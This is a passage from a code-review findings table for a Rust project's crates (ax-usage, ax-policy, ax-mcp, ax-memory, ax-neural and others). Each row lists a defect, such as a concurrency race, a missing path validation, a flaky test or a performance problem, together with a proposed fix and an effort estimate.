| M164 | `crates/ax-usage/src/context_authority.rs:383` | Approval path is unwired, discards the mandatory reason, and replay approval has no membership check | Either wire the approval flow end to end or mark the module experimental and trim the public surface. Persist reason, actor and timestamp in an approvals table; apply the membership check to replay approval; derive the a… | M |
| M165 | `crates/ax-usage/src/context_authority.rs:645` | list_manifest_summaries runs schema DDL plus two queries per manifest, with no limit | Ensure schemas once per process, select all sealed columns in the list query and verify in memory, LEFT JOIN the latest replay run, and paginate. | M |
| M166 | `crates/ax-usage/src/context_authority.rs:945` | Manifest seal hashes untrimmed provider and snapshot ids while the row stores them trimmed | Normalize the manifest once (trim, empty to None) before both sealing and binding, and encode optional fields unambiguously in the seal (for example a presence marker plus the value). | S |
| M167 | `crates/ax-usage/src/context_authority.rs:1079` | Receipt seal joins item fields with '\|', so different receipts can share one seal | Seal a length-prefixed or JSON-array encoding of the fields (or pass each field as its own NUL-delimited pair, as seal() already does for keys and values). | S |
| M168 | `crates/ax-usage/src/context_authority.rs:2118` | Unit tests assert wall-clock limits and leak databases | Drop the timing assertions (or move them to a benchmark), return the Database from the helper so it is closed on drop, and factor the receipt and manifest setup into one fixture function. | S |
| M169 | `crates/ax-usage/src/context_cache.rs:582` | Unscoped cache API is dead code that loads full bodies and crosses project boundaries | Delete the unscoped entry points (or make them pub(crate) test helpers), store the summary in a column at write time, and keep only the project-scoped API public. | M |
| M170 | `crates/ax-usage/src/context_export.rs:194` | Loader always claims a closed inventory, accepts unknown sessions, and the integrity verdict is self-referential | Return an error when agent_sessions has no row for the id, set inventory_closed from real session state, propagate the spec query error, and either re-read the store for verification or rename the coverage field to say w… | S |
| M171 | `crates/ax-usage/src/context_export.rs:791` | Redaction leak check compares the raw prompt with JSON-escaped text and ignores outcomes; the hash of a redacted field is still exported | Walk the JSON values and compare string leaves with the raw prompt and outcome, check outcomes as well, and replace the turn hash with a salted or omitted value when any field of that turn is redacted. | S |
| M172 | `crates/ax-usage/src/continuity.rs:327` | Conflict resolution compares timestamps as strings and keeps both sides of a tie; the fixture harness ships in the production crate | Parse timestamps into DateTime<Utc> at the boundary, break ties deterministically (for example by id or version), compare versions numerically, and move the scenario fixtures behind #[cfg(test)] or a dev-only feature. | M |
| M173 | `crates/ax-usage/src/cursor_state.rs:304` | A single parameter without a string id discards the whole model label | Replace the `?` with `let Some(id) = ... else { continue };` and accept boolean values as well as strings. | S |
| M174 | `crates/ax-usage/src/durable.rs:652` | search and read load the whole ancestry into memory and return the working view without a cap | Push the filter into SQL (instr(lower(body), ?) with LIMIT, or FTS5), page `read` with a limit and offset, and escape or fence entry bodies when rendering. | M |
| M175 | `crates/ax-usage/src/mcp_audit.rs:554` | Transcript fallback matches other projects by slug substring | Remove the substring fallback or accept only exact slug equality after normalising both sides; test `subagents` against the path components below agent-transcripts instead of the whole path string. | S |
| M176 | `crates/ax-usage/src/mcp_audit.rs:1063` | Each audit starts up to four language-server processes with no timeout, before the cheap conditions are checked | Evaluate `enrichment.inbound_count > 0 && !joined.contains("lsp enrich")` first, cache the PATH probe per process (OnceLock), and run the version check with a short timeout (spawn + wait_timeout/kill). Cache pick_best_tr… | S |
| M177 | `crates/ax-usage/src/output_format.rs:1` | output_format.rs is not part of the crate | Delete the file, or add the module and fix the two defects first: return an error when the existing config does not parse, and strip only recognised `<ax_...>` tags. | S |
| M178 | `crates/ax-usage/src/period.rs:94` | Period resolution fails when local midnight does not exist on the start or end date | Use `.earliest()` and, when that is None, step forward to the first valid local time (try 01:00, or add an hour until it resolves). Also reject custom ranges where from > to. Add tests with a fixed-offset helper that tak… | S |
| M179 | `crates/ax-usage/src/pricing.rs:168` | user_override_for re-reads and re-parses pricing.toml on every price lookup | Keep the user-file model map as a separate field in PricingConfig when loading (user_models) and match against it in user_override_for; no disk access after the first load. | S |
| M180 | `crates/ax-usage/src/pricing_fetch.rs:28` | Artificial Analysis, benchmark and coding-agent code is dead but still shapes the API and adds queries | Either remove the AA/benchmark/agent path (types, parsers, upserts, report fields, the per-row benchmark query) or wire it up behind aa_api_key(). If it stays, replace the per-row query by one LEFT JOIN and correct the c… | M |
| M181 | `crates/ax-usage/src/reuse_cache.rs:513` | Preflight session context re-hashes every cited file for every cached entry, synchronously | Evaluate index_unchanged before disk_unchanged, memoise hash_file results in a HashMap<path, Option<hash>> for the duration of the call, and run the disk pass in spawn_blocking (also for store_reply and lookup). | S |
| M182 | `crates/ax-usage/src/savings.rs:2184` | import_agent_logs re-reads and re-parses every transcript on every call, and the web Savings page calls it on load | Load (agent, session_id) -> source_mtime once, skip files whose mtime is not newer (use `>`), run the file parsing in spawn_blocking or with tokio::fs + line streaming, and wrap one session's events in a single transacti… | M |
| M183 | `crates/ax-usage/src/savings.rs:2466` | Tests change process-wide state without a guard and reuse fixed temp paths | Add a small RAII env guard (sets on creation, restores on drop) under one shared lock for all env-dependent tests, pass the mode/cap as parameters to the functions under test where possible, and use tempfile::tempdir() f… | M |
| M184 | `crates/ax-usage/src/spec_hierarchy.rs:151` | The full schema, including a write, is re-applied on every hierarchy call | Run the migration once per pool (OnceCell keyed by pool or at Database::open), move import_review into SCHEMA, and keep read paths read-only. | M |
| M185 | `crates/ax-usage/src/spec_hierarchy.rs:323` | Large duplicated surfaces: two copies of the spec schema, twin conflict builders, and an unused approval entry point that trusts caller-supplied roles | Keep one schema/migration module for the spec tables, make the conflict builder generic over the artifact kind, mark approve_artifact #[cfg(test)] or remove it, rename blake3_hex to sha256_hex, and move the tests into se… | M |
| M186 | `crates/ax-usage/src/spec_hierarchy.rs:529` | Optimistic-concurrency checks run in deferred transactions and conflicts are detected by substring match on the error text | Start these transactions with BEGIN IMMEDIATE, return a typed error enum (Conflict, Missing, Db) instead of String, and map UNIQUE violations on (id, version) to Conflict. | M |
| M187 | `crates/ax-usage/src/spec_hierarchy.rs:1977` | import_review queue grows by one full body per turn and has no dedupe by content | Key the queue on (id, content_hash) or skip when the latest row for the id has the same hash; return distinct ids. | S |
| M188 | `crates/ax-usage/src/spec_registry.rs:213` | approve_revision is not atomic and fails halfway on a duplicate linked file | Dedupe the seal list, compute hashes first, run all DB changes in one transaction, write the file to a temp name and rename it before commit (or roll back on write failure). | M |
| M189 | `crates/ax-usage/src/spec_registry.rs:562` | insert_revision allocates the next version with SELECT MAX+1 outside a transaction | Use one transaction started with BEGIN IMMEDIATE, or a single `INSERT ... SELECT COALESCE(MAX(version),0)+1 ... WHERE NOT EXISTS (same content_hash)` statement, and report drift check failures instead of defaulting to "n… | S |
| M190 | `crates/ax-usage/src/spec_registry.rs:999` | Spec ids from truncated slugs merge unrelated plans, and the file-count cap is not enforced inside a directory | Include a short hash of the source path or full prompt in the id, check the cap inside the loop, and return or log capture errors. | M |
| M191 | `crates/ax-usage/src/spec_registry.rs:1577` | Several spec tests read the developer's real home directory and race on the AX_HOME_DIR variable | Take HOME_LOCK and an IsolatedHome in every test that reaches spec_context_block (or inject the home directory and recent list as parameters), and restore AX_USAGE_DB in a guard. | S |
| M192 | `crates/ax-usage/src/store.rs:347` | Additive migrations ignore every error, not only "duplicate column" | Check pragma_table_info before altering (as spec_hierarchy::add_column_if_missing does) or ignore only errors whose message contains "duplicate column name"; return the others. | S |
| M193 | `crates/ax-usage/src/tokenizer.rs:309` | Cache-counter tests assert exact deltas on process-global counters and use fixed temp paths | Assert on a per-path observation (e.g. expose a test-only cache lookup) or use `>=` deltas; create files with tempfile::tempdir(). | S |
| M194 | `crates/ax-usage/src/turn_lifecycle.rs:80` | Session id and turn id are joined into the snapshot path without validation | Validate both ids at the top of every public function with the existing reuse_cache::usable_session rule (and additionally reject "."/".."), or hash the session into the directory name. | S |
| M195 | `crates/ax-usage/src/turn_lifecycle.rs:146` | Changed-file detection misparses git status output and attributes pre-existing dirty files to every turn | Use `git status --porcelain=v1 -z` and parse the NUL-separated records (handling the two-path rename form), snapshot the dirty set at turn_begin and subtract it at finish, and run git through tokio::process with a timeou… | M |
| M196 | `crates/ax-usage/src/turn_lifecycle.rs:270` | Turn snapshots are read-modify-written with no lock, a shared temp file name, and a millisecond-based id | Take an advisory file lock (or keep turns in SQLite with a transaction), write through a unique temp name, and add a random or counter component to the turn id. | M |
| M197 | `crates/ax-usage/src/working_context.rs:238` | Adding one new item marks all existing stale notes as fresh | Keep the old fingerprint on add/update while the snapshot is stale (only compact, or an update that replaces every section, should refresh it), and extend the existing duplicate-add test to a new-item add. | S |
| M198 | `crates/ax-usage/src/working_context.rs:435` | Working-context updates are load/modify/save without a transaction, and a corrupt row blocks even `clear` | Wrap load+save in a BEGIN IMMEDIATE transaction (or compare-and-swap on content_hash), and handle `clear` before load / treat an undecodable row as empty with a warning. | S |

### ax-policy, ax-skill-catalog, ax-quality (21)

| Id | Location | Finding | Fix | Effort |
|---|---|---|---|---|
| M199 | `crates/ax-policy/src/agents_share.rs:313` | Several code paths hard-code .agents although policy.agentsDir is configurable | Use config::agents_dir_name(project_root) in all of these places and remove the repository-specific template path from the guard exemption. | S |
| M200 | `crates/ax-policy/src/bootstrap.rs:385` | Bootstrap validates the user's own domain graph with seed rules and writes files before validating | Restrict the description check to ids from entities(), report user-graph problems as warnings, run all validation in a dry pass before the first write, and require kebab-case for project rule ids. | S |
| M201 | `crates/ax-policy/src/config.rs:268` | .ax.json alias is honoured for some settings and ignored for others | Resolve the config path once (first existing of ax.json, .ax.json) in one function and use it for every read and write. | S |
| M202 | `crates/ax-policy/src/config.rs:607` | Tests depend on the developer's real home directory and on hand-copied schemas | Add a test helper that points AX_HOME_DIR at a temp dir (or make the global config path injectable), open test databases through ax_db::Database::open as history.rs already does, use tempfile::tempdir in the bootstrap te… | M |
| M203 | `crates/ax-policy/src/hierarchy.rs:115` | policy_layers reloads and re-parses all config files five times per call | Load the PolicyConfig, the workspace root and the agents directory name once at the top of policy_layers and pass them down. Group the roots by scope in memory. | S |
| M204 | `crates/ax-policy/src/ide_seed.rs:673` | Five copies of the same seed routine, and a doc comment that contradicts the behaviour | Route all dedicated files through write_if_missing_or_stale with a per-file staleness predicate, correct the comment (or honour force for user-editable files such as the Continue MCP config), and compose the blocks from … | M |
| M205 | `crates/ax-policy/src/index.rs:534` | policy_disk_stale reports stale forever for shadowed ids and stubs, and never sees deletions | Compute the expected winner per id across layers first (last layer wins), compare only that file, hash the same bytes that import hashes, and also compare the set of ids on disk with the set of file-backed rows. Load all… | M |
| M206 | `crates/ax-policy/src/matcher.rs:218` | Contextual skills are ranked by priority only; the match score is ignored | Sort by score first, then priority, then name. | S |
| M207 | `crates/ax-policy/src/parse.rs:20` | Frontmatter split ends at the first line that merely starts with --- | Scan line by line for a line that equals `---` (after trimming `\r`), handle the empty-frontmatter case, and return a validation error for unknown status / scope values instead of defaulting. | S |
| M208 | `crates/ax-policy/src/stacks.rs:147` | Stack detection applies the ignore list to the project root and its parents | Skip the filter for depth 0 (`entry.depth() == 0 \|\| !IGNORE_DIRS.contains(..)`) and drop the ancestors check, which filter_entry already covers, or run it on `path.strip_prefix(root)` only. Add a test with a temp project… | S |
| M209 | `crates/ax-policy/src/stacks.rs:333` | apply() replaces the configured stack list with only the ids of the current call | Write `lock.stacks.keys()` (the union) to the config in apply, as remove() already does. Compute the policy dir once in status without creating it, and report drift only when disk differs from both the locked hash and th… | S |
| M210 | `crates/ax-quality/src/bootstrap.rs:703` | A new reqwest client is built for every Sonar request and reachability is re-probed in each helper | Keep one client in a OnceLock (as container.rs does for the blocking client), check reachability once per public entry point and pass the result down, and cache the runtime probe result for the duration of one discover c… | S |
| M211 | `crates/ax-quality/src/bootstrap.rs:1089` | encode_query produces invalid percent-encoding for non-ASCII characters | Encode per UTF-8 byte (iterate `value.bytes()`), or use the `url` / `percent-encoding` crate or reqwest's `.query(&[...])`, and use it for every query parameter including the token name. | S |
| M212 | `crates/ax-quality/src/sonar.rs:210` | ensure_running runs blocking container commands on the async runtime | Wrap the container calls in tokio::task::spawn_blocking (the scan itself is already run that way in ax-web ship.rs). | S |
| M213 | `crates/ax-quality/src/sonar.rs:461` | Sonar token is passed on the command line and can be written to a properties file | Pass the token through the child environment: cmd.env("SONAR_TOKEN", t) for the native scanner and `-e SONAR_TOKEN` (name only, value inherited from cmd.env) for the container. Never write it to the properties file. | S |
| M214 | `crates/ax-quality/src/sonar.rs:743` | Properties-file scan path is unreachable | Remove write_scan_properties and the two branches, or lower the decision so long lists really go through the file (and then fix the token and concurrent-file issues). | S |
| M215 | `crates/ax-skill-catalog/src/audit.rs:819` | Audit brief embeds skill-controlled text without escaping | Collapse whitespace, cap length (for example 200 characters) and escape '<' and '>' for every interpolated value; cap check and suggestion in parse_verdict. | S |
| M216 | `crates/ax-skill-catalog/src/remote.rs:147` | git clone receives the remote without an option terminator | Insert cmd.arg("--") before the URL, reject remotes that start with '-', and restrict accepted schemes to https, ssh and scp-style git@ forms. Apply the same to the duplicate in ax-cli. | S |
| M217 | `crates/ax-skill-catalog/src/source.rs:43` | GitHub shorthand parser accepts any two slash-separated strings | Restrict owner and repo to [A-Za-z0-9._-] and return 'unrecognized skill source' otherwise; add explicit handling (or a clear error) for other scp-style git URLs. | S |
| M218 | `crates/ax-skill-catalog/src/source.rs:87` | URL parsing drops the port and splits branch names on the first slash | Parse with url::Url, keep scheme and port when rebuilding the clone URL, percent-decode query values, and when the first-segment reference fails retry with longer prefixes (or document that slashed branch names need --re… | M |
| M219 | `crates/ax-skill-catalog/src/wellknown.rs:73` | materialize_well_known joins and deletes an unvalidated skill name | Call validate_skill_name(skill_name) at the top of materialize_well_known, and validate each `file` by components (only Component::Normal allowed) rather than by substring checks. | S |

### ax-mcp, remote MCP, ax-admin (40)

| Id | Location | Finding | Fix | Effort |
|---|---|---|---|---|
| M220 | `crates/ax-admin/build.rs:11` | Build script does not watch the Command Center sources the UI is built from, and runs `npm install` on each rebuild | Add `cargo:rerun-if-changed=../ax-web/web-ui/src` (and that package's lock file). Use `npm ci` so the build is reproducible and never edits the lock file. | S |
| M221 | `crates/ax-admin/src/mcp.rs:21` | The admin-tool list is duplicated in Rust and TypeScript and decides timeouts by name | Derive the behaviour from what the server sends: choose the long timeout from a tool annotation in tools/list (or from readOnlyHint == false) and let the UI compute admin access from the same field, leaving one list at m… | M |
| M222 | `crates/ax-admin/src/mcp.rs:433` | Concurrent calls on an expired MCP session can report 'unknown project' or discard a fresh session | Carry the session id used by the request into the retry decision: retry when the request was sent with a session, and clear the cached session only if it still equals that one (compare-and-clear under the mutex). | S |
| M223 | `crates/ax-admin/src/server.rs:649` | Editing a connection is a read-then-write across awaits and can bring back a removed connection | Add a Store::update(id, FnOnce(&mut SavedConnection)) that fails with unknown_connection when the id is gone, and apply the edit inside one `app.store(...)` closure. | S |
| M224 | `crates/ax-admin/src/store.rs:184` | connections.json has no cross-process protection; two ax-admin processes overwrite each other | Take an exclusive lock file in the home directory at startup and refuse to start a second instance (print the running URL), or re-read and merge under a file lock in commit(). | S |
| M225 | `crates/ax-admin/tests/admin.rs:1214` | Timing-dependent assertions and permission-based failure injection can fail on loaded or root CI runners | Use tokio's paused clock for the sign-in watcher tests (make ABANDON_POLL injectable like the grace period), assert ordering instead of durations for the slow-server test, and inject the write failure through the Store (… | M |
| M226 | `crates/ax-mcp/src/context_budget.rs:193` | Budget selection re-serializes and re-tokenizes the whole reply for every candidate block | Count each block's tokens once, select greedily on the sums, then render and run the exact self-describing convergence a single time for the final set (dropping the last block and retrying if the exact count overshoots). | M |
| M227 | `crates/ax-mcp/src/daemon.rs:183` | Idle shutdown can fire with a client just accepted, and it aborts its own task | Increment the client count synchronously in the accept loop before spawning. In the idle task, take the handle out of `idle_task` without aborting when the caller is that task (or skip disarm_idle when shutdown is called… | S |
| M228 | `crates/ax-mcp/src/daemon.rs:544` | Line reads from daemon and proxy peers are unbounded, and an I/O error skips per-connection cleanup | Read with a cap (for example `take(MAX_LINE)` around the reader, or read_until with a length check) and close the connection when it is exceeded. Run the `end(connection)` cleanup on all exit paths (wrap the loop in an i… | S |
| M229 | `crates/ax-mcp/src/daemon.rs:596` | Every failed request is answered with JSON-RPC code -32601 (method not found) | Have RequestOutcome carry an error code (METHOD_NOT_FOUND for the unknown-method arm, INTERNAL_ERROR / INVALID_PARAMS otherwise) and use it here and in the stdio server. | S |
| M230 | `crates/ax-mcp/src/ppid_watchdog.rs:74` | A failed parent-pid lookup is reported as pid 0 and read as 'parent changed' | Return Option<u32> from parent_pid and skip the tick when it is None; on Unix use libc::getppid(), which cannot fail. | S |
| M231 | `crates/ax-mcp/src/proxy_pump.rs:224` | After a daemon restart the new daemon never receives the client's `initialize` | Remember the client's initialize request (and the initialized notification) in the pump and replay them to a new daemon before forwarding other lines, discarding the replayed response. | S |
| M232 | `crates/ax-mcp/src/remote/auth.rs:156` | JWT validation uses zero clock leeway | Allow a small leeway (30-60 s), as RFC 7519 recommends, and make it configurable. | S |
| M233 | `crates/ax-mcp/src/remote/config.rs:127` | allowed_origins are validated but not canonicalized, so valid entries may never match | Replace each entry with `u.origin().ascii_serialization()` during validate(), as is done for public_url, and reject entries with a query or fragment. | S |
| M234 | `crates/ax-mcp/src/remote/oauth.rs:36` | Raw sqlx error text is returned to unauthenticated OAuth callers | Log the sqlx error server-side and return a generic 'server_error' with HTTP 500; use unsupported_grant_type / invalid_request / invalid_grant as RFC 6749 defines them. | S |
| M235 | `crates/ax-mcp/src/remote/server.rs:1047` | Host-control credential is validated after the lease, heartbeat, watchers and socket are created | Read and validate the environment variable at the top of serve_on, before publications::register and bind. | S |
| M236 | `crates/ax-mcp/src/replication_credentials.rs:43` | replace() cannot overwrite a stored credential that fails to parse | Treat an unparsable previous value as None (nothing to roll back to) and continue with the write, logging that the old value was discarded. | S |
| M237 | `crates/ax-mcp/src/server.rs:96` | Every stdio error is reported as JSON-RPC 'method not found' (-32601) | Return a typed error (enum with InvalidParams / Internal / MethodNotFound) from handle_request and map it to -32602 / -32603 / -32601; log the internal message on the remote path. | S |
| M238 | `crates/ax-mcp/src/server.rs:410` | The query pool adds no concurrency; three branches run the same code | Remove the pool and the duplicated branches, or implement it for real (read-only connection pool without the engine mutex) and test that two read calls overlap. | S |
| M239 | `crates/ax-mcp/src/server.rs:452` | Synchronous telemetry persist and per-line session file lookup on every tool call | Record usage in memory and let the existing background flush persist it; resolve the session id once per call (and never for remote engines) and pass it to the trace buffer. | S |
| M240 | `crates/ax-mcp/src/tools.rs:784` | preflight() is a 630-line function and the remote post() handler is 520 lines | Split preflight into block builders that each return Option<ContextBlock> plus delivered keys; split post() into parse/validate, authorize_call, normalize_args and run stages with one shared const for the chat-id keys; m… | L |
| M241 | `crates/ax-mcp/src/tools.rs:2659` | Tool schemas and advice do not match what the handlers accept | Derive schema and argument parsing from one typed struct per tool (serde + schemars), list every accepted action, add limit/depth where the hint refers to them, and mark purge as destructive. | M |
| M242 | `crates/ax-mcp/src/tools.rs:2668` | Every preflight, ax_session call and cacheable tool call loads the whole files table | Persist one index fingerprint/generation value that sync and index update, and read that single row; load per-file hashes only for the files a cached reply cites. | M |
| M243 | `crates/ax-mcp/src/tools.rs:3336` | Graph tools accept unbounded limit, depth and size arguments | Clamp in one place: e.g. limit<=50, depth<=6, maxLinesPerSnippet<=2000, maxSourceChars<=200_000, cycles/api limit<=500; return the effective values in the reply. | S |
| M244 | `crates/ax-mcp/tests/remote_admin.rs:126` | The two remote test files duplicate the fixture, key generation and request helpers | Extract one `tests/common/mod.rs` with the project builder, signing material, token helper and request helper, and use it from both files. | M |
| M245 | `crates/ax-mcp/tests/remote_admin.rs:757` | Index-timeout test depends on wall-clock limits that can be exceeded on a loaded machine | Wait on a completion signal instead of sleeping (for example poll until `hold_project`/a test hook reports the index as finished, with one generous overall deadline), or raise the deadlines and make them a shared constan… | S |
| M246 | `crates/ax-mcp/tests/remote_mcp.rs:18` | remote_mcp tests do not isolate the usage database or AX_MCP_TOOLS | Move isolate_usage_db() into a shared tests/common module and call it from the fixtures of all three files (or let RemoteState/McpEngine take the usage database path as a parameter so no process-wide environment variable… | S |
| M247 | `crates/ax-remote-client/src/client.rs:207` | A provider error without `iss` leaves the sign-in pending for five minutes | When state is valid and `error` is present, complete the attempt with the denial (no code is accepted on that path, so the mix-up defense is not weakened); keep the strict issuer check for responses that carry a code. | S |
| M248 | `crates/ax-remote-client/src/client.rs:308` | Finished sign-in attempts count against the limit of 16 pending attempts | Count only entries with state == "pending" for the limit, and drop finished entries after a short retention (or once their status has been read). | S |
| M249 | `crates/ax-remote-client/src/client.rs:608` | logout cannot remove a keychain secret whose metadata entry is missing, and blocks the async runtime | In logout, always delete the keychain entry for the URL (treat a missing metadata row as 'nothing to revoke remotely'), and run the credential calls in spawn_blocking. In save(), read and validate the metadata list befor… | S |
| M250 | `crates/ax-remote-client/src/client.rs:644` | Every proxied request takes two file locks, reads the metadata file and reads the OS keychain | Cache the access token and its expires_at in the proxy loop and call access_token() only when it is within the 30 s margin or after a 401. | S |
| M251 | `crates/ax-remote-client/src/client.rs:648` | The proxy and the access check advertise text/event-stream but can only parse JSON | Either send only `Accept: application/json`, or parse `data:` frames when the content type is text/event-stream. Give bounded_json a caller-supplied context so MCP replies do not report OAuth errors. | S |
| M252 | `crates/ax-remote-client/src/credentials.rs:91` | Windows deletes the connection file before the rename, based on a wrong assumption | Delete the cfg(windows) block and rely on rename; remove the temp file when rename fails. Create the temp file with mode 0600 at open time instead of chmod after writing. | S |
| M253 | `crates/ax-remote/src/azure_devops.rs:22` | Azure DevOps client has no timeout and returns the REST URL as the PR link | Build the client with `.timeout(Duration::from_secs(30))`, return `https://dev.azure.com/{org}/{project}/_git/{repo}/pullrequest/{id}` (or `_links.web.href`), and include a bounded part of the error body in the Err text. | S |
| M254 | `crates/ax-remote/src/azure_devops.rs:96` | Azure DevOps reviewer requests ignore the HTTP status and use a request shape the API does not have | Use `PUT {base}/pullrequests/{id}/reviewers/{reviewer_id}?api-version=7.1` with a `{"vote":0}` body, check `status().is_success()` and return the status plus response text on failure. Add a test against a local HTTP serv… | S |
| M255 | `crates/ax-remote/src/config.rs:5` | RemoteConfig::default() has an empty provider, unlike the serde default | Implement Default for RemoteConfig by hand with provider = default_provider(), and add a test that `toml::from_str::<ShipConfig>("")` equals ShipConfig::default(). | S |
| M256 | `crates/ax-remote/src/github.rs:48` | GitHub reviewer request reports success for 4xx/5xx replies | Use the typed call `self.client.pulls(owner, repo).request_reviews(pr.number, reviewers, [])`, or pass the response through `octocrab::map_github_error` before returning. | S |
| M257 | `crates/ax-remote/src/github.rs:60` | list_comments returns only the first page of conversation comments and never review comments | On GitHub also page through `pulls().list_comments(Some(number))` and map path/line; follow pagination for both endpoints. On Azure return Err with the status for non-2xx replies, and skip system and deleted comments. | M |
| M258 | `crates/ax-remote/src/provider.rs:34` | Three of the four provider methods and the reviewers map are unused | Either remove the unused methods and the `reviewers` field until the feature is built, or finish them with status checks and tests against a local HTTP server. Re-export the two section types and export config_path direc… | S |
| M259 | `crates/ax-remote/src/ship_config.rs:223` | Saving the config rewrites the whole file: comments are lost, key order changes per save, and the write is not atomic | Edit the document with toml_edit so untouched keys and comments stay, use BTreeMap for the two maps, and write to a temp file in .ax followed by rename. | M |

### ax-memory, ax-context, ax-reasoning (17)

| Id | Location | Finding | Fix | Effort |
|---|---|---|---|---|
| M260 | `crates/ax-context/src/directory.rs:78` | unsafe_index_root_reason only recognises '/', 'C:\' and an exact HOME string | Compare Paths, not strings: refuse when canonical.parent() is None, and canonicalise HOME before comparing (dunce or strip the verbatim prefix on Windows). Move the regexes into OnceLock statics. | S |
| M261 | `crates/ax-memory/src/scope.rs:35` | assert_scope accepts absolute paths that escape the project through '..' | Reject ParentDir in both branches (or lexically normalise before starts_with) and reject paths with a Prefix component that are not absolute. | S |
| M262 | `crates/ax-memory/src/turns.rs:38` | compress_hunk slices a String at a fixed byte offset and can panic | Truncate on a char boundary (walk back with is_char_boundary, as ax-context/source_store.rs already does) and use .get(..10) for the date. | S |
| M263 | `crates/ax-memory/src/turns.rs:173` | Seven hand-written INSERT paths into memories set different column subsets | Introduce one `insert_memory(executor, NewMemory)` that derives every dependent column and runs in a transaction, generic over Executor so the graph-episode path can share it; define the recall-only kind set once as a co… | L |
| M264 | `crates/ax-memory/tests/backfill.rs:5` | Eleven test files build their own temp dir from temp_dir() + pid instead of tempfile::tempdir() | Use tempfile::tempdir() everywhere (create `.ax/turns` inside it where the test needs the `.ax` layout) and drop the manual remove_dir_all calls; a shared `tests/common/mod.rs` with `open_project_db()` removes the repeat… | S |
| M265 | `crates/ax-memory/tests/brain.rs:892` | Assertion on memory_vec_map uses unwrap_or(0), so a failing query makes the test pass | Use `.unwrap()` when the table is expected to exist at that point, or assert explicitly on `sqlite_master` first. Also assert that the map row count is 1 after the middle 'hash-v1' indexing step so the removal is actuall… | S |
| M266 | `crates/ax-memory/tests/brain.rs:979` | a_git_capture_lands_in_the_archive runs git under the developer's global configuration | Move one git helper into a shared tests/common module used by brain.rs and history.rs that sets GIT_CONFIG_GLOBAL and GIT_CONFIG_SYSTEM to /dev/null (NUL on Windows), GIT_CONFIG_NOSYSTEM=1, commit.gpgsign=false and core.… | S |
| M267 | `crates/ax-memory/tests/brain_scale.rs:152` | 'p95' over 5 runs is the maximum, and the latency budgets only run by hand | Raise RUNS (for example 50) so the percentile is meaningful, or label the value as max. Wire the 100k variant into a scheduled/nightly CI job on a quiet runner and record the numbers rather than relying on manual runs. | S |
| M268 | `crates/ax-memory/tests/memory_bench.rs:29` | Tautological assertion: a path joined onto dir always starts with dir | Delete the assertion, or assert on what the bench actually touched (for example query `pragma_database_list` on the pool and check the file is under dir). Read AX_MEMORY_BENCH_OUT first with an `expect` message. | S |
| M269 | `crates/ax-memory/tests/query_incident.rs:66` | Second corruption test can skip the corruption step and duplicates 30 lines of setup | Extract `async fn damaged_db() -> (TempDir, PathBuf)` with the strict assertions and use it in both tests. | S |
| M270 | `crates/ax-memory/tests/turns.rs:171` | Test names and module doc say old turns are deleted, while the assertions prove they are kept and demoted to tier t3 | Rename to ..._is_backed_up_then_archived / prune_demotes_only_old_turn_memories / p3_failed_backup_demotes_nothing, and in p3 also assert the tier is unchanged (not 't3') after the failed backup. | S |
| M271 | `crates/ax-reasoning/src/config.rs:391` | A key resolved from config key_env can be sent to a different, auto-detected provider | When the URL comes from auto-detection, always use the key from the same provider spec (or refuse: a key without a URL is a configuration error). Report key_source and origin consistently in offload_status. | S |
| M272 | `crates/ax-reasoning/src/config.rs:441` | ax-reasoning has two tests; precedence, config writing, stripping and the HTTP path are untested, and the one env test mutates process-global state | Split resolve_offload into a pure function taking (config, env lookup closure) and table-test it. Test write_offload_config against AX_HOME_DIR pointing at a tempdir (malformed file, array root, existing index section pr… | M |
| M273 | `crates/ax-reasoning/src/reasoner.rs:21` | strip_agent_directives drops real content lines and does not fully collapse blank runs | Only strip outside numbered source/code-fence regions (track fence state), or have format_explore_text mark its own directive lines with an unambiguous prefix that the stripper matches exactly. Collapse blank runs with a… | M |
| M274 | `crates/ax-reasoning/src/reasoner.rs:61` | ExploreOffloadMeta is threaded through three call sites but never used | Either use the meta (structured log on each call: source, project, status, latency) or remove the parameter and the struct. | S |
| M275 | `crates/ax-reasoning/src/reasoner.rs:78` | A new reqwest::Client (TLS config, connection pool) is built on every offload call | Keep one client in a OnceLock and pass the timeout per request with RequestBuilder::timeout; cache the resolved config keyed by the config file's mtime. | S |
| M276 | `crates/ax-reasoning/src/reasoner.rs:106` | Every explore blocks up to 20 s on a slow or unreachable offload endpoint, with no back-off | Add a short connect_timeout (1-2 s), reject timeout_ms == 0, and keep a small process-wide circuit breaker (skip offload for N seconds after a transport failure). | S |

### ax-neural, ax-pi (37)

| Id | Location | Finding | Fix | Effort |
|---|---|---|---|---|
| M277 | `crates/ax-neural/src/bakeoff.rs:20` | challenger_admitted re-parses the fixture and re-scores it on every call | Cache the result in a std::sync::OnceLock<bool>. The comment 'no process-global bake-off cache' can stay true for the report data while the boolean is cached. | S |
| M278 | `crates/ax-neural/src/bakeoff.rs:532` | Tests mutate process environment variables that other tests in the same binary read | Pass the ablation switches as an explicit options struct into score_coding/recall_for_prompt instead of reading the environment, or put every env-touching test behind one shared mutex (serial_test) and move them to their… | M |
| M279 | `crates/ax-neural/src/bakeoff.rs:1244` | Ignored measurement tests write to fixed /tmp paths and into docs/, and pin repository-dependent counts | Turn these into `examples/` or an xtask that takes an output path, or write to tempfile and print the path. Run them against a frozen input file rather than the live source tree. | M |
| M280 | `crates/ax-neural/src/code_aware.rs:155` | hybrid_rank recovers its result by parsing trace strings | Have select() return the exact and linked id lists as typed fields (for example in Selection or an internal struct) and build the trace from them, and use HashSet for membership. | S |
| M281 | `crates/ax-neural/src/code_discovery.rs:129` | Discovery time budget does not cover the per-node link scan, and fan-out is spent on rejected targets | Build a HashMap<&str, &CodeCandidate> and a source -> links index once per call, use HashSet for `seen`, and count fan-out only for targets that are actually added. | S |
| M282 | `crates/ax-neural/src/config.rs:99` | One invalid neural field resets the whole section; unknown keys are ignored | Collect field errors and keep the valid fields, report unknown keys in config_error, include the serde error text, and surface config_error in the error returned by feedback/predict when they are refused. | M |
| M283 | `crates/ax-neural/src/dispatch.rs:131` | Database errors are swallowed in predict and share | Propagate with `?`, or add an explicit field such as `"modelsError": "..."` to the reply when a read fails. | S |
| M284 | `crates/ax-neural/src/dispatch.rs:217` | CPU-bound and blocking work runs directly on the async runtime | Wrap the pure computations in tokio::task::spawn_blocking, read RSS on macOS with a syscall (libc::proc_pidinfo / mach task_info) or in spawn_blocking, and only load edges for predict when they are needed. | M |
| M285 | `crates/ax-neural/src/dispatch.rs:250` | learn runs on stored feedback even when feedback collection is disabled | Decide the intended rule and code it directly: either return early when feedback is disabled, or drop the config check and return 'no rows' when the export is empty. | S |
